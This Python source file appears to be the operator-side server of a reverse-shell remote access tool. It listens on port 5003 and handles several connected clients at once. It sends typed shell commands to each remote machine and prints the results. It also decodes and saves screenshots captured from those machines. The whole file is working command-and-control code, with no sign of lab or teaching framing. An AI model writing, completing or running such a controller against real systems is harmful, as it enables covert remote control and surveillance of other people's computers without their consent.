import base64
import socket
import threading
from datetime import datetime

server_host = "0.0.0.0"
server_port = 5003
BUFFER_SIZE = 16 * 1024 * 1024  # 16MB buffer for large data
SEPARATOR = "<sep>"


def handle_client(client_socket, client_address):
    try:
        cwd = client_socket.recv(BUFFER_SIZE).decode()
        print(f"[+] Connection from {client_address[0]}:{client_address[1]} | CWD: {cwd}")

        while True:
            # Receive command from server operator
            command = input(f"{cwd}$> ").strip()
            if not command:
                continue

            client_socket.send(command.encode())

            if command.lower() == "exit":
                print(f"[-] Closing connection to {client_address[0]}")
                break

            # Receive all data until SEPARATOR
            buffer = ""
            while True:
                data = client_socket.recv(BUFFER_SIZE).decode()
                if not data:
                    break
                buffer += data
                if SEPARATOR in buffer:
                    break

            # Split into output and cwd
            try:
                results, cwd = buffer.split(SEPARATOR, 1)
            except ValueError:
                results, cwd = buffer, cwd

            # Handle screenshot command
            if command.strip().lower() == "screenshot":
                try:
                    img_data = base64.b64decode(results)
                    filename = f"screenshot_{datetime.now().strftime('%Y%m%d_%H%M%S')}.png"
                    with open(filename, "wb") as f:
                        f.write(img_data)
                    print(f"[+] Screenshot saved to {filename}")
                except Exception as e:
                    print(f"[-] Error saving screenshot: {str(e)}")
            else:
                print(results)

    except Exception as e:
        print(f"[-] Error with {client_address[0]}: {str(e)}")
    finally:
        client_socket.close()


def main():
    s = socket.socket()
    s.bind((server_host, server_port))
    s.listen(5)  # Allow up to 5 pending connections
    print(f"[*] Listening on {server_host}:{server_port}...")

    while True:
        client_socket, client_address = s.accept()
        print(f"[+] Accepted connection from {client_address[0]}:{client_address[1]}")
        client_thread = threading.Thread(
            target=handle_client,
            args=(client_socket, client_address)
        )
        client_thread.start()


if __name__ == "__main__":
    main()